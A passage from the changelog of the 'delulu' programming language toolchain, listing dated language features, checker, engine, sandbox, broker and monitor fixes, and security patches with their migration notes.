  counts the map's pairs.

### math and the checked forms, 2026-11-09

- **Added (RW 2.38, D-V2-223):** math, written as methods, pure, on both engines.
  - `Int`: `abs`, `min`, `max`, `clamp(lo, hi)`, `pow(e)`, and the checked forms `checked_add`, `checked_sub`,
    `checked_mul`, `checked_div` and `checked_rem`. Each is an `Option[Int]` that is `None` exactly where the operator
    would stop the program (DL0901 overflow, DL0902 a zero divisor).
  - `Float`: `abs`, `min`, `max`, `clamp`, `sqrt`, `floor`, `ceil`, `round` (half away from zero), `trunc`, `pow`, `sin`,
    `cos`, `tan`, `asin`, `acos`, `atan`, `atan2`, `exp`, `ln`, `log10`, `is_nan`, `is_finite`, and `to_int`, the checked
    way to an `Int` (`None` for a NaN, an infinity or a value past the range; `int(x)` still saturates).
  - The transcendental functions are the `libm` crate's, so every OS prints the same digits. They are not always the
    correctly rounded digits: `1.0.exp()` is one ulp above e.
  - `abs` of `Int`'s minimum and a `pow` past the range are DL0901. A negative `Int` exponent, and `clamp` with
    `lo > hi` or a NaN bound, are DL0908. A `Float` never faults: a NaN or an infinity is its answer.
  - Methods, not functions, so a program's own `fn abs` or `fn max` keeps its meaning. `abs(x)` is DL0301, and its
    message says to write `x.abs()`; `n.sqrt()` on an `Int` is DL0405, and its message says `float(n).sqrt()`.
- **Fixed:** the WASM engine refused every math method in a module compiled without the checker's types, as a
  Verified plugin is recompiled from its DIR.
- **Fixed (`delulu fmt`, FMT-MATCH-ARM-1):** a `match` that is another `match` arm's value was printed on one line,
  its block arms and their statements joined by `;`. It is laid out on its own lines now, so `fmt` reformats a file
  holding one; five in the repository were.
- **Fixed (`delulu fmt`, FMT-FLOAT-EXP-1):** a `Float` literal below 1e-4 or from 1e16 up is printed with an exponent
  (`1.0e-300`), not with every digit. Its value is unchanged.

### only a `var` is reassigned, 2026-11-08

- **Changed (RW 2.46, D-V2-222) — breaking for a program that reassigned a `let`:** assigning a `let` binding, a
  parameter, a `for` loop's variable or a pattern's binding (`x = …`, `x += …`) is now DL0207, naming which it is. Only
  a `var` is a variable, as DL0207's explanation always said. The checker never read the difference.
  - **To migrate:** `delulu fix <file>` applies the new exact repair `let-to-var`, which rewrites `let x` to `var x`
    and nothing else, so the program runs as it did. For a parameter or a loop's variable, bind a `var` from it.
  - A field or an index written through any binding (`p.x = 1`, `xs[0] = 1`, `out.push(x)` on a `let out = []`) is
    unchanged: the value's reference capability decides that write, not the binding.
  - No program in the repository's corpus, examples or Book did this. Two programs models wrote in the AI usability
    pilot did, and its record is re-scored (`measurements/ai-usability/METHODOLOGY.md`). The Agent Skill now says it.
- **Fixed (RW 2.47):** a name bound by a pattern to plain data could not be stored in a record's field:
  `Some(v) => { p.x = v }` was DL1603 *"undetermined capability"*. An `Int`, `Str`, `Bool`, `Float` or handle bound by
  `Some`, `Ok`, `Err` or a program's own variant is now `val`. A record or a list taken out of a pattern is still
  refused there (RW 2.45).
- **CI (RW 7.31):** the `formal` job's TLA+ checker is pinned (v1.7.4) and checked by SHA-256, and its downloads are
  cached, so an outage of GitHub's release downloads no longer turns a push red.

### compound assignment, `x += 1`, 2026-11-08

- **Added (RW 2.34, D-V2-221):** compound assignment, `+=`, `-=`, `*=`, `/=` and `%=`, on a local, a record's field and
  a list's index (`total += n`, `a.n *= 2`, `counts[i] += 1`).
  - `t op= e` means `t = t op e`: the same types, refusals and faults as the long form, on both engines. An index write
    runs on the interpreter only (RW 3.32).
  - The place written is found once, before the right side runs. A right side that changes a name the target reads
    still writes the place that was read.
  - A target holding a call (`xs[xs.len() - 1] += 1`) is refused with DL0207: bind the index first.
  - `delulu fmt` prints it as written.
- **Fixed (RW 3.31):** on `--engine wasm`, comparing `None` with an `Option` of a record (`find(xs, id) == None`) was
  DL1201. It compiles and answers as the interpreter does.

### a sandboxed run's fault is in its envelope and its report, 2026-11-06

- **Fixed (RW 6.75, D-V2-219):** under `--sandbox` a fault the program ended at (DL0902, DL0905, …) reached the
  `--json` envelope and the `--report-out` report as `diagnostics: []`, and the code appeared only on the guest's
  stderr. Both now carry it, as an unsandboxed run's do: its code, its words, and its call, labelled as the guest's
  report. A refusal made by the host is reported as the host's own, with `missing_grants` (RW 6.73). The sandbox
  channel's goodbye gains an optional field; its protocol version is unchanged, and older guests still work.

### the MCP server runs calls side by side, honours a cancel, and declares each tool's output, 2026-11-06

- **Fixed (RW 6.74, D-V2-218):** `delulu mcp` answered one request at a time, so a `ping` sent behind a slow call waited
  for it, and `notifications/cancelled` was ignored: a cancelled call still ran to its end and answered. Now:
  - up to four tool calls run at once, and `ping`, `initialize` and `tools/list` are answered at once;
  - a cancelled call is stopped, its child process killed, and not answered, as the protocol asks;
  - replies may arrive in a different order from the requests, so match them by `id`.
- **Added (RW 6.74, D-V2-218):** every tool that answers with the CLI's envelope declares `outputSchema`: the
  `delulu schema envelope` document, naming the command's own payload where a closed schema describes it.
- **Fixed:** `delulu schema chain` did not describe `capabilities[].requested_computed`, which `atlas chain --json`
  writes, so `schema validate chain` refused the chain of any program holding a capability. It is described now.

### a refusal for one grant names every grant the run lacks; `run --preflight`, 2026-11-06

- **Added (RW 6.73, D-V2-217):** when `run` stops for a grant (DL0703), the refusal names every grant the program's
  text asks for that this run does not hold, so an agent pays one run, not one per grant. The list appears:
  - as `missing_grants` on the `--json` envelope and in the `--report-out` report;
  - as a pointer at each other call;
  - as one line of `--grant` flags after the message.

  The list is what `delulu authority FILE --within <the run's grants>` would say. On `--engine wasm` the run report now
  records the fault, as the interpreter's report did.
- **Added (RW 6.73, D-V2-217):** `run --preflight` checks the program's text against the run's grants before `main`
  starts, on an ordinary run and under `--sandbox`. A grant the run lacks is DL0703 naming every one; nothing runs and
  no partial file is left. Without the flag a run is still decided at each use, as before. A scope the program computes
  is still decided at its call. A `.dwx` refuses the flag by name.

### a deep recursion is DL0905 under a capped address space and under `hostile-agent`, 2026-11-06

- **Fixed (RW 3.29, D-V2-216):** a recursion deep enough for DL0905 aborted the process instead, with *"has overflowed
  its stack"*, no diagnostic and no `--report-out` report. This happened under a `ulimit -v` below about 940,000 KiB,
  and inside a sandbox guest under `--sandbox-profile hostile-agent` or `--limits mem` up to 768 MiB. The guest's case
  was reported as `{exit 1, ran: true}`. The CLI now runs on the largest stack the host grants, and each interpreter
  takes the depth bound that fits that stack. A sandbox guest also keeps its stack within half the memory ceiling the
  OS enforces on it. So the program stops with DL0905, exit 1, and a report. When the host's stack lowered the bound
  below 10,000, the fault says so: *"recursion depth exceeded (the bound is N here: …)"*. With the full stack granted,
  nothing changes.

### every `main` the checker accepts runs on WASM and as a `.dwx`, 2026-11-06

- **Fixed (RW 3.28, D-V2-215):** `build --target wasm` exited 0 for `fn main()`, or a `main` that returns a value, and
  wrote a `.dwx` whose every run stopped with DL0904 (*"expected 0 arguments, got 1"*, *"expected 1 results, got 0"*):
  the WASM host calls `main` with the root and takes no result. Such a `main` is now called through a wrapper in the
  host's shape — the root passed on only when `main` takes it, and what it returns discarded — exactly as the
  interpreter runs it, so `run --engine wasm` and the built `.dwx` print what the interpreter prints and exit 0.

### the language server and `edit` check a module as its package, 2026-11-06

- **Fixed (RW 6.72):** `delulu lsp` checks a file that is a module of a package (under the `src/` of the nearest
  `delulu.toml` above it) as that package: the check `delulu check <package-dir>` runs, with every open buffer in place
  of its file on disk, and every open module of the package is republished from that one check. The shipped
  `examples/greeter/src/main.delulu` showed `DL0301 unknown name salutation` and `shout_count` while the package checked
  clean; it shows nothing now. An effect the manifest does not allow shows its `DL1009` at the top of each open module,
  saying where in `delulu.toml` it lies, as does an error in a module no editor has open. A code action applies only a
  repair that edits the document it is asked in. A loose file is checked alone, as before.
- **Fixed (RW 6.69, D-V2-214):** `delulu edit` on a module of a package checks the package with the edited text in
  place — its manifest ceiling included — and reports the package's authority before and after, so `--if-checks`
  writes only an edit the whole package accepts, and `widened` names what the edit adds. A body adding `Net` to the
  greeter's `main` used to answer `before: null`, `widened: null` and 0 errors, and was written under `--if-checks`;
  it is refused with `DL1009` now. **An id must name the file's own package**: `fn:BOGUSPKG/greeter.main` was accepted
  and edited `greeter.main`; it is refused now, as is an id with no package part (`fn:greeter.main`).

### a monitor ends clean only when the chain says someone else ended it, 2026-11-06

- **Fixed (RW 7.29, D-V2-213):** `delulu monitor watch` with a dead-man armed ended *"was revoked — nothing left to watch"*,
  exit 0, whenever it found no record of its own dead-man firing — even when it could not read the chain, or the chain did
  not hold the revocation. It now ends clean only on someone else's revocation recorded since its dead-man was armed, or
  its node's TTL; otherwise it ends as a failure that says it cannot tell by whom (its dead-man may have fired).

### a plugin's export is handed out only at a type that covers it; signing commands refuse unknown options, 2026-11-06

- **Fixed (security, RW 4.95, D-V2-210):** `p.get` checks the export against the function type the program asks for
  (rule R-Get): exact parameter and return types, and the export's effect row inside the requested one. A narrower row
  or other types are refused as `VerifyFailed` before the export can run. Until now only the name was checked, so a
  program could take a `! {Write}` export as `! {}` and write a file from a function `check` and `delulu authority`
  called pure, past a package's ceiling. The check holds inside a plugin's export too, at the plugin's own `get` of a
  plugin it is handed. **A program that typed an export narrower than it is is refused now**: type it as the export is
  (`delulu plugin inspect FILE.dpx --json`, `exports`).
- **Fixed (RW 4.96, D-V2-211):** a `load` whose program asks for `Plugin[Contained]` is refused as one (`NotGranted`,
  before a byte is read): a program loads only Verified plugins in this build. Such a request used to run a Verified
  plugin under the other class's rules, or refuse a Contained one saying the program had asked for `Plugin[verified]`.
- **Fixed (RW 4.97, D-V2-212):** `keygen`, `sign`, `verify-sig`, `publish`, `add` and `login` refuse an option their
  usage does not document (exit 2, nothing done). `verify-sig art.dwx --kye KEY` used to drop the key pin and say
  *valid*. Their usage now names the options they already read — `sign --key-name`, `publish --registry`, `keygen
  --dangerously-allow-insecure-perms` — and `toolchain --json` lists them; `verify-sig` no longer lists `--hybrid`,
  which it never read.

### a fired dead-man's two timing lines on one clock, 2026-11-06

- **Changed, in `broker.log` and in `delulu monitor watch`'s standard error (RW 7.25):** the daemon's line about a fired
  dead-man names when it began serving on the wall clock (milliseconds since the Unix epoch), and the monitor's line
  names when its dead-man was armed, so a beat can be followed from its sending to its stamping. The monitor's line also
  names its longest whole turn step by step, the turn that ended the watch apart from it, and its longest sleep between
  turns against the poll it asked for. Nothing a program or a grant sees changes.
- **Added, to the hand-run `witness.yml`:** `repeat` runs a selection many times in one job and counts every run, and
  `stress` runs busy loops beside it, one CPU each.

### a beat that arrived in time keeps its dead-man however late its hand-over, 2026-11-05

- **Fixed (RW 4.98, D-V2-209): the broker daemon could revoke a monitor that had beaten in time.** It stamps each request
  as its reader finishes reading it, then hands it to the loop that judges dead-men. A beat stamped before a judgment
  and handed over after it was not counted, so a starved reader thread could fire a healthy monitor's dead-man and revoke
  every run under it. Now a beat read whole is noted, under the lock the judgment is made under, and counted from when it
  was heard. Only a beat of this protocol version whose key proves it counts, and it buys one period, as a handled beat
  does. Incomplete connections, wrong keys, beats of another version (refused DL1406) and other traffic still cannot hold
  a silent monitor's dead-man off: each is tested.

### a fired dead-man names its last beats, and a monitor its own, 2026-11-05

- **Added, to `broker.log` (RW 4.98, RW 7.25): when a dead-man fires, the daemon names its last four beats.** For each:
  when its reader stamped it, when the serve loop took it, when it was handled, and when its answer was written (or that
  it was not, and why), each in milliseconds since the daemon began serving. It also says how many requests were waiting
  and how many connections a reader still held. Only armed dead-men's beats are kept, for at most 256 nodes. A reader that
  takes 100 ms or more after its connection was accepted to stamp a request, or that holds a stamped request that long
  before handing it to the serve loop, is named too. Nothing a program or a grant sees changes.
- **Added, to `delulu monitor watch`'s standard error:** a watch that ends on an error, with a dead-man armed, names its
  last six beats (when each was sent, by the watch or the beater, how long its answer took and whether it was kept, or
  that it is still waiting for one), and its longest turn of the watch. It says so before it waits for its beater. The two lines together say whether a revoked monitor's beats were sent, and when the
  daemon saw them.

### PUT, PATCH and DELETE requests, each judged by its method, 2026-11-02

- **Added: `http.put(url, headers, body)`, `http.patch(url, headers, body)` and `http.delete(url, headers)`**, each with a
  `_with_secret` form that carries one `Secret[Str]` in one header, sent only to the secret's audience (D-V2-208, RW
  2.12). A program mints `root.http(["api.example.com:PUT,DELETE/v1/**"])` and the operator grants the same; an entry
  naming no methods allows GET alone, so no grant written before widens. Under one that does not name the method the
  request is refused at the call, DL0904, *"a `DELETE` to … is outside the methods the grant names for it"*. Each is
  judged by its method on every hop, by the broker (the chain's `use` names it, OCSF `http_request.http_method`), by
  `authority --within` and in `authority --json`'s `requests`. They run from a `--sandbox` guest (the host performs them)
  and on `--engine wasm`. The primitive table's version goes from 8 to 9 (additive): a `.dpx` built against 8 is refused
  DL1503 and rebuilt.
- **Redirects keep a PUT, a PATCH and a DELETE on a 301 or 302**, by the Fetch standard's rule: only a POST becomes a GET
  there, and a 303 makes every method a GET with no body. A request that keeps a method other than GET is sent only to
  the origin the program named; a redirect elsewhere is refused (`body-elsewhere` for one with a body, the new reason
  `method-elsewhere` for a DELETE), and the program is told `Refused`. A POST's redirects are unchanged.

### DL0414 offers to rename a binding never read, where that changes nothing, 2026-11-02

- **Added: DL0414 carries a repair, `prefix-underscore`** (D-V2-207, RW 2.32). It names the binding and every assignment
  to it `_x`, which says the binding is meant to go unread and changes nothing the program does. A person decides: an
  unread binding may be a mistake the rename would hide, so the repair is `requires_human` and `delulu fix` never
  applies it. **It is not offered where `_x` already means something inside the binding's scope** (an outer `_x` read
  or assigned there, a later `_x` an assignment would reach, a function or constant `_x` called or read), because there
  the rename would change what the program does. A new repair id is additive (`STABILITY.md` §1).
- **Changed: the editor offers the edits of a repair a human decides.** The language server dropped the edits of every
  `requires_human` repair, so such an action did nothing. One that carries edits now offers them, is never preferred
  (a client's automatic fix never takes it) and says *"a human decides — review before applying"*; one with no edit is
  documentation, as before. `requires_human` stays in the action's `data` for a harness to refuse by policy.

### the editor renames a type or an effect everywhere it is written, 2026-11-02

- **Fixed: renaming a type or an effect in the editor left most of its uses behind** (RENAME-TYPES-1, RW 2.31). The
  language server looked for one in function signatures and constants alone, so renaming a type missed another type's
  fields, an actor's fields and parameters, a `let x: T` annotation and a closure's signature, and renaming an effect
  missed the rows of actors, closures and tests. The renamed program did not check. Find-references had the same gap.

### a warning for a binding never read (DL0414), 2026-11-02

- **Added: DL0414, a warning for a `let` or `var` binding never read** (D-V2-206, RW 2.30). A binding nothing reads
  before its block ends is named at its line: a value computed and dropped, a name shadowed before it was used, a `var`
  only ever assigned. Writing through a binding to a field or an element reads it, since the record or list may be
  shared. A name that begins with `_` is exempt. It is a warning: the program still checks and runs. A new diagnostic
  code is a minor, additive change (`STABILITY.md` §5).
- **Fixed: the Book's `05_secrets` sample printed *match* whatever the check answered.** It now branches on the answer.

### what an assignment's index holds is checked, asked for and judged, 2026-11-02

- **Fixed: the index in `xs[e] = v` was never checked** (INDEX-TARGET-1, D-V2-205, RW 2.29). The interpreter evaluates
  `e`, but the checker never looked at it. So an effect there joined no row: a function with no row printed through
  `xs[noisy(c)] = 9`, `delulu check` was clean and `delulu authority` listed it under *pure fns*. An unknown name, a
  `Str` index and a base that is no list passed too, and faulted when they ran. Now the index is checked as one that is
  read: its effects are the function's (DL0501), its names resolve (DL0301), it is an `Int`, and the base is a list
  (DL0405).
- **Fixed: a `consume` in an index ends its binding** (the same). The reference-capability pass never walked the index,
  so a list sent to an actor there could be read after it. That is DL1602, as it is one line up.
- **Fixed: `authority`, `--grants`, `--within`, the atlas and the editor see the index** (the same). A capability minted
  there, a file written, a request or a secret sent, an embedded-Python import and a plugin `load` were missing from
  what each reports. `--within` answered *within* for a write it answers *exceeds* for one line up. The capability check
  held at run time throughout.
- A program `delulu check` passed can now be refused. Each one broke a rule the reference already states, and none of
  the programs the repository ships is among them.

### a warning for a `match` arm no value reaches (DL0413), 2026-11-01

- **Added: DL0413, a warning for an arm no value can reach** (D-V2-204, RW 2.28). The first arm that matches wins, so an
  arm whose every value an earlier arm already matches never runs. Examples: `x => …` above `Red => …`, `Red` or `0`
  twice, `Some(_)` above `Some(Red)`, a `_` after `true` and `false`. Each of these checked clean, with no word. The
  checker now names the arm, and, in a second span, the earlier arm that completes its cover. It reports an arm only when it has proved it unreachable, under the exhaustiveness search's
  own limit. It is a warning: the program still checks and runs as its arms say. A new diagnostic code is a minor,
  additive change (`STABILITY.md` §5), and no program the repository ships has such an arm.

### a pattern binding spelled like a constructor of the matched type is refused, 2026-11-01

- **Changed: in a `match`, a lowercase name spelled like a constructor of the type being matched is refused, DL0302**
  (RW 2.26, D-V2-203). A lowercase name in a pattern is a new binding, so over `type T = foo | bar` the arms
  `foo => 1, bar => 2` matched every `T` with the first arm and answered 1 for `bar`, on both engines and with no word
  from the checker. Such a binding would shadow the constructor as a second definition would, so it is refused. The
  message names the constructor, and a repair (`match-the-constructor`) writes its call form: `foo()`, or `cell(_)`
  for a constructor with a field. That form already matched the constructor on both engines. A binding spelled like
  another type's constructor is not affected. **Breaking** for a program holding such a binding: it checked under 1.x,
  and its later arms never ran.
- **Fixed: `delulu fmt` printed a lowercase nullary constructor's pattern `foo()` as `foo`** (FMT-CTOR-1). That is a
  binding, so formatting changed what the program meant: the arm matched every value. It keeps the call form now. A
  capitalized or qualified name prints bare, as before. Found by the formatter's identity law over the repository's
  programs, on this change's own accepting program.

### the interpreter's measured costs cut, 2026-11-01

- **Changed: the interpreter runs loops and calls faster, with the same output** (RW 3.24, D-V2-202). Measured on a Linux
  VM of four vCPUs, each the minimum of three rounds interleaved with the previous build: Study C's
  `nested_calls_macro` 144 → 117 ms, `fib_recursive_24` 42 → 38 ms and `loop_sum_1m` 157 → 148 ms, and a merge sort and a
  quicksort of 100,000 `Int`s 3.9 → 3.5 s. A lookup passes a scope that cannot hold the name without reading it, a call's
  scope is made with room for its parameters, and the module's maps from names no longer hash with SipHash. The
  interpreter is still a tree-walker, about 100× slower than `--engine wasm` on computation: `docs/for-agents.md` says
  which engine to choose.

### a flag's value that cannot be read is refused, 2026-11-01

- **Fixed: a value a flag cannot read is a usage error (exit 2), and nothing runs** (RW 6.49). Each was read as no value,
  the default: `run --seed abc` ran unseeded, `--clock bogus` on the real clock, and `--epoch-ms`, `--actors-threads`,
  `--foreign-max-ret` and `--sim-step` on their defaults. So did `test --seed abc`, and `test --seed` with no value at
  all. `atlas --budget abc` built under the default budget. Now each says `was given a value it cannot read: --seed
  `abc``. A readable value runs as before.
- **Fixed: `atlas`'s query verbs (`node`, `callers`, `calls`, `why`, `path`) refuse an option they do not know, an
  option with no value, and a value they cannot read** (RW 6.49). They refused none, though they share the graph
  command's parser, which did.

### `run --engine` refuses a value it does not know, 2026-11-01

- **Fixed: `delulu run --engine` takes `interp` or `wasm`, and refuses any other value** (RW 6.48). Any other value ran
  the program on the interpreter and exited 0, so `--engine wsam`, a typo of `wasm`, ran on the other engine and said
  nothing. Now it is a usage error (exit 2), `unknown --engine `wsam` (interp | wasm)`, and nothing runs, as
  `--isolation` and `--broker` already refused theirs.

### a name a constructor and a function share is the constructor, 2026-11-01

- **Fixed: where a function shares its name with a constructor of the module's own sum type, the interpreter builds the
  constructor, as the checker always said** (CTOR-SHADOW-1, RW 2.25, D-V2-201). The interpreter called the function, so
  a value the checker typed `Shape` was the function's `Int`. An effectful function named like a pure constructor wrote
  from a program `delulu authority` called "provably pure", with no special grant. A capitalized function passed as a
  value faulted *"not callable"* (DL0907), and now runs. The WASM engine built the constructor where the call had an
  expected type, and called the function where it had none (`let h = Wrap(c)` printed there too); it now builds the
  constructor in both, and binds `let d = Dot` as the constructor, which it refused (DL1201). A constructor whose name
  is lowercase, which the checker admits, now runs on the interpreter as a value and as a call (it was *"unbound
  name"*).
- **Fixed: on the WASM engine, a local function value named like a prelude builtin is called** (WASM-BUILTIN-SHADOW-1,
  RW 2.27, D-V2-201). `let str = fn(x: Int) -> Str { "local" }` then `str(5)` ran the builtin there, so a checked
  program printed other values than on the interpreter. The prelude's free functions are pure, so no effect moved.

### a call through a local reaches what the local holds, 2026-11-01

- **Fixed: a call by a name that a local binds goes to what the local holds** (LOCAL-CALLEE-1, RW 2.24, D-V2-200). The
  interpreter asked only whether the local held a closure. A plugin's export kept in a local named like one of the
  module's functions therefore called that function instead. With an export typed pure and a module function that
  prints, `delulu why Write` said the program cannot write, and the run printed. It needed `--grant plugin=`, and the
  console capability still bounded the effect. The WASM engine runs no plugins and was not affected.

### a closure reads each name as it was where the closure was written, 2026-11-01

- **Fixed: a closure no longer reads a name that a `let` binds after the closure was made** (LATE-LET-1, RW 2.23,
  D-V2-199). A `let` binds a new name for the statements after it, and the checker types a closure's names as they
  were where the closure is written. Both engines read them when the closure ran, in the scopes it was made over, so a
  later `let` in one of those scopes was what it read. A closure typed pure could call an effectful function that a
  later `let` gave its callee's name, and print from a program `delulu authority` called "provably pure". Through
  `Secret.map` that printed a secret's plaintext with no `Declassify` anywhere. A later `let` of another type made an
  `Int` addition yield a string. The granted capabilities still bounded every effect: without `--grant console` nothing
  printed.
- **Changed, for a program that relied on it:** a program that makes a closure, then a `let` of a name the closure
  reads (in the same block or one around it), then calls the closure, now reads the earlier binding on both engines,
  as the checker always said. A closure still shares a `var` it reads or assigns with the code that made it. On the
  WASM engine some such programs now compile that were refused (DL1201).

### an e-stop goes before the requests waiting at the broker, 2026-10-31

- **Fixed: the operator's e-stop and a monitor's quarantine are handled before every request waiting at the broker
  daemon** (ESTOP-QUEUE-1, RW 4.53, D-V2-198). The daemon answers one request at a time, and while another writer holds
  the audit chain each request that records waits up to 5 s for it. A `grants revoke` behind four such requests answered
  `DL1401 … did not answer within 15s`, told its operator to start a broker that was running, and the revocation landed
  about 25 s after it was pulled. Now a revocation waits only for the request the daemon is handling: on the same held
  chain it answered in 9.8 s, revoked, and said the chain could not record it. A request it overtakes is decided against
  less authority, never more, and a dead-man is still judged as of the earliest request waiting, so a beat that arrived
  in time keeps it.
- **Changed: a broker that accepted a request and did not answer it in time is said to be running.** Every DL1401 said
  "start it with `delulu broker start`", and `broker status`, `stop` and `rotate-key` said "broker not running" (`stop`:
  "nothing to stop"); now they say it did not answer and point at its `broker.log`, which names each late answer, and
  `delulu explain E-DL1401` says so. Exit codes, and `broker status --json`'s `{"running": false}`, are unchanged.

### a sent secret leaves no copy of its bytes in the run, 2026-10-31

- **Fixed: once a run has sent a broker-held secret, no copy of its bytes stays in the run's memory** (RW 4.67,
  D-V2-196). Under `--broker daemon` a secret's bytes enter the program's process only to be sent to an origin its grant
  names, and the copies made on the way to the wire — the broker's answer, each header, the serialized request — were
  freed without being cleared: one stayed in the run's heap until the run ended, on the interpreter and on the WASM
  engine. Now, while a send's bytes are in the process, `delulu` zeroes every block it frees, on every thread, and a scan
  of the run's memory after the send finds none. What a program can do is unchanged; outside a send, a free costs one
  atomic load.
- **Documented: a process of the broker's own user can ask it for a secret's bytes, as it can read them in
  `secrets.json`** (RW 4.66, D-V2-197). The broker's socket admits exactly whom its state directory admits, and
  `docs/DEPLOYMENT.md` §5 now says so; a second OS account (Tier 2) is the boundary between them.

### a use its capability refuses is recorded refused, never allowed, 2026-10-31

- **Fixed: the audit chain no longer records `use allow` for a call the program's own capability refuses** (RW 4.79,
  D-V2-195). A capability may hold less than the node it was minted under — `root.fs_write("./data/sub")` under
  `fs.write=./data`, one host of the node's, a path or a method fewer — and the broker was asked about the call first,
  against the node's grant: it recorded `allow`, and the capability then refused the call (DL0904). Under `--broker daemon`
  each such write or request left an allowed use that never happened, on the interpreter, the WASM engine and a sandboxed
  guest alike. Now the capability judges first, in the same words, and the broker is not asked; it records one `use`
  `deny` naming `refused_by: capability`, `code: DL0904`, a `reason` (`outside-scope`, `other-host`, `outside-path`,
  `other-method`, …) and, for a request, its path and method — never its query. A monitor's `denies=N/MS` counts it. A read
  is recorded only where a Guard rule makes reads round-trip, as before.
- **Changed: a call its capability refuses is refused DL0904 under every custody.** Under the daemon a Guard rule could
  answer it first — DL1410 told an agent to request a permit for a read its own capability could never make, and a `warn`
  rule warned and recorded `guard_warn` — as could a revoked or expired lease (DL0801, DL1402, DL1403). Those codes now
  answer the next call the capability allows. Nothing that was refused runs, and nothing that ran is refused.

### a sandboxed run's fault names its place, 2026-10-31

- **Improved: under `--sandbox` the guest's fault names its line and column** (RW 6.39). It printed `guest: error[DL0904]:
  …` alone, where an ordinary run points at the expression, because the guest was never told the program's name. The
  host now sends the file's last component with the program, and the guest's fault reads as the ordinary run's, each
  line marked `guest:` as before. The host's directories are never sent. What the guest may reach is unchanged.

### `list_dir` runs on the WASM engine and in a `.dwx`, 2026-10-31

- **Added: `Cap[FsRead].list_dir(path)` on `--engine wasm` and `build --target wasm`** (the agent test campaign's A7, RW
  6.46). It was DL1201 *"WASM codegen does not support the method `.list_dir`"*, so a program that walked a directory ran
  on the interpreter alone. The WASM host lists as the interpreter does, after the same custody and scope checks and at
  the same pinned path: the same names (in the operating system's order, on both engines), the same `IoErr`s, the same
  DL0904 past the scope, and the same effect trace, record for record. A module that does not call `list_dir` compiles
  byte for byte as before.

### a `ref` list refused at a `val` parameter names both ways to pass it, 2026-10-31

- **Improved: DL1603 at an argument names the two ways out** (the agent test campaign's A13, RW 6.45). A list filled
  through a `ref` helper and handed to `fn total(xs: List[Int])` was *"cannot store `ref` (aliases as `ref`) where `val` is
  required (argument `xs`)"*, and nothing said what to do; the agent rewrote its program as recursion. The refusal now says
  the parameter's type names no reference capability, which reads as `val`, and names both remedies: declare the parameter
  `box` if the function only reads it, or pass a copy (a list's `.concat([])`). A parameter that writes `val` gets no
  such advice. `delulu explain DL1603` has the case. What is refused is unchanged.

### `delulu authority` names the scopes a program requests, 2026-10-31

- **Changed: the human authority report names a capability's requested scope** (the agent test campaign's A8, RW 6.44).
  `FsRead   (scope granted at runtime)` became `FsRead   ./data (requested; the grant decides)` for a program whose source
  says `root.fs_read("./data")`; only `--json` had listed it. A kind that another minting site computes at run time says
  so: `./data (requested, and one computed at run time; the grant decides)`. A kind whose scope the source never writes
  keeps `(scope granted at runtime)`. The Atlas's digest prints the same line.
- **Added: `requested_computed`** on each capability of `delulu authority --json`, true where a minting site of the kind
  computes its scope (an additive field; the report's schema describes it).

### a source file that is not UTF-8 is refused at its first bad byte, 2026-10-31

- **Improved: a `.delulu` file that is not UTF-8 is DL0101 at its first bad byte, exit 1** (the agent test campaign's
  C11, RW 6.43). It was a usage error, exit 2, quoting the standard library's *"stream did not contain valid UTF-8"*, with
  no place; under `--json` its envelope counted an error and listed no diagnostic. Now: *"this file is not UTF-8: 0xE9
  here begins no UTF-8 character — DeluluLang source is UTF-8; save the file as UTF-8"*, with its line and column, in
  either channel. `delulu explain DL0101` says so. What is refused is unchanged.

### a keyword in a module's name is refused as a keyword, 2026-10-31

- **Improved: `module t.actor` and `module fn` say that a keyword cannot be part of a module's name** (the agent test
  campaign's C9, RW 6.42). They were *"expected end of statement"*, at the `.` before the keyword or, for `module fn`, at
  the next line's item, since the line break after a keyword does not end a statement. The refusal is now DL0201 at the
  keyword, once, and the item on the next line is still read; an `import` the same. What a module's name may be is
  unchanged: every name that was accepted still is (`true`, `new`, a dotted name), and every keyword was refused before.

### wasmtime 48.0.8, for RUSTSEC-2026-0422, -0423 and -0424, 2026-10-31

- **Security: wasmtime 48.0.7 → 48.0.8** (with its Cranelift and Pulley crates, 30 packages, patch releases only). Three
  wasmtime advisories were published on 2026-10-30: typed functions with `i31` or `nullref` arguments
  (RUSTSEC-2026-0422), host-created struct types with supertypes (-0423), and borrowed resources passed between components
  (-0424). None was reachable here: the engine turns off garbage-collected types, function references and the component
  model (`harden_wasm_features`), and the host creates no such types and calls no such functions. The gate asks for the
  fixed release all the same, and it is taken.

### an actor's death and a recursion too deep read alike on both engines, 2026-10-31

- **Fixed: the line for an actor that died printed its fault's words raw** (RW 6.40, TERMINAL-TEXT-1). A behaviour's failed
  assertion quotes its values, so a program could write control sequences onto the operator's terminal through it, and
  with a carriage return overwrite the line with words of its choosing. They are escaped now, as a run's fault is.
- **Improved: an actor that dies on the WASM engine is named, as on the interpreter**: *"actor Div died in `go`: division
  by zero [DL0902] (its later messages will be dropped and counted)"*. It was only counted.
- **Improved: a recursion too deep (`DL0905`) on the interpreter is placed at the call that went one deeper**, as the WASM
  engine places it. It named no place.

### a write through an index names a list element, 2026-10-31

- **Fixed: DL1604 for `xs[i] = v` on a `val` list said "cannot write a element"** (RW 6.41). It says *"cannot write a list
  element through a `val` receiver"* now, as a `push` or a `pop` does. What is refused is unchanged.

### a fault on the WASM engine reads as the interpreter's, at the same place, 2026-10-31

- **Improved: a run's fault on `--engine wasm` names the line and column of the expression that faulted** (the agent test
  campaign's B5, RW 6.38). It named no place, and its code twice: *"error[DL0904]: WASM engine: WASM trap: DL0904: path
  `../forbidden/secret.txt` escapes the granted scope"*, where the interpreter pointed at the call. It now reads as the
  interpreter's: the code once, the same words, the same `-->` line and `runtime fault here`. This holds for a refusal the
  host makes (under the broker daemon too), a trap in the program's own code, and either inside a called or a generic
  function; `--json` carries the span. A recursion too deep for the WASM engine's stack is placed at the call that went
  one deeper. A `.dwx` names its file and says the same words: it has no source to point into.
- **Changed: an index out of bounds is placed at the whole `xs[i]`** on the interpreter, as a unary or a binary fault is.
  It underlined `xs` alone.
- What a program may do, and what either engine refuses, is unchanged. So is the compiled code: a `.dwx` is byte for byte
  what it was.

### a stopped broker daemon no longer revokes a healthy monitor, 2026-10-29

- **Fixed: a broker daemon that was stopped or not scheduled revoked every monitor whose dead-man it held, and every run
  under them** (DEADMAN-DEAF-1, D-V2-194). A dead-man judged each beat by when the daemon read it. So beats a healthy
  monitor sent while the daemon was not running (stopped, swapped out, or not scheduled on a busy host) counted as late,
  and the monitor was told it "sent no beat". A dead-man now counts only the time the daemon could hear, and a stop is
  left out of every period. A monitor that is itself stopped or killed is still revoked one period after its last beat.
